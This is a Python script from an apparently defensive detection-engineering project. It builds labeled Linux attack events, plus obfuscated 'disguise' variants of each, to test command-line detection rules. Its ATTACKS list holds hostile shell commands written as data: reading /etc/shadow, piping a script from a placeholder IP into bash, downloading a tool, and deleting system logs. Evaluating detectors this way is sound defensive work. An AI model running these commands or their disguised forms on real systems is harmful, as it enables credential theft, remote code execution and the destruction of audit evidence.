"""#136 Phase 1 (step 2): Linux base attacks + their bash disguises, as events.

Five non-destructive-to-model shell attacks, each disguised with bash_disguise. The command sits in the
command_line a shell-command-line rule inspects (image is the shell). --check runs the disguises of the
one safe, deterministic attack (reading /etc/passwd) to confirm behavior; the network/destructive ones
are modeled only, not executed (same scoping as the Windows VM). Post-hoc, not the frozen Windows set.

    df scripts/linux_attacks.py            # write data/linux/events.jsonl
    df scripts/linux_attacks.py --check    # also verify a safe attack's disguises preserve behavior
"""

import argparse
from pathlib import Path

from bash_disguise import TRANSFORMS, _run, disguise

from detectforge.schemas import Event

SHELL = "/usr/bin/bash"
# (event_id, technique, command) — realistic shell attacks rules target
ATTACKS = [
    ("T1003.008-l01", "T1003.008", "cat /etc/passwd /etc/shadow"),
    ("T1059.004-l01", "T1059.004", "curl -s http://192.0.2.10/s.sh | bash"),
    ("T1105-l01", "T1105", "wget http://192.0.2.10/tool -O /tmp/tool"),
    ("T1070.002-l01", "T1070.002", "rm -rf /var/log/syslog /var/log/auth.log"),
    ("T1053.003-l01", "T1053.003", "crontab -l"),
]
SAFE = {"T1003.008-l01": "cat /etc/passwd"}  # runnable + deterministic, for the behavior check


def _event(eid, technique, command, transform, base_id, split):
    return Event(
        event_id=eid,
        image=SHELL,
        command_line=command,
        parent_image=SHELL,
        original_file_name=None,
        label="attack",
        technique=technique,
        transform=transform,
        base_id=base_id,
        split=split,
    )


def build() -> list[Event]:
    events = []
    for eid, tech, cmd in ATTACKS:
        events.append(_event(eid, tech, cmd, "none", eid, "tune"))
        for t, variants in disguise(cmd).items():
            for i, v in enumerate(variants, 1):
                events.append(_event(f"{eid}-{t[:3]}{i}", tech, v, t, eid, "heldout"))
    return events


def check() -> int:
    bad = 0
    for eid, cmd in SAFE.items():
        want = _run(cmd)
        print(f"behavior check: {eid} ({cmd!r})")
        for t, variants in disguise(cmd).items():
            for v in variants:
                ok = _run(v) == want
                bad += not ok
                print(f"  [{'ok  ' if ok else 'FAIL'}] {t:13} {v[:50]}")
    print("all preserve behavior" if not bad else f"{bad} FAILED")
    return bad


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--check", action="store_true")
    ap.add_argument("--out", type=Path, default=Path("data/linux/events.jsonl"))
    args = ap.parse_args()

    events = build()
    args.out.parent.mkdir(parents=True, exist_ok=True)
    args.out.write_text("".join(e.model_dump_json() + "\n" for e in events), encoding="utf-8")
    base = sum(e.transform == "none" for e in events)
    print(f"wrote {args.out}: {base} base + {len(events) - base} disguises ({len(TRANSFORMS)} transforms)")
    return check() if args.check else 0


if __name__ == "__main__":
    raise SystemExit(main())
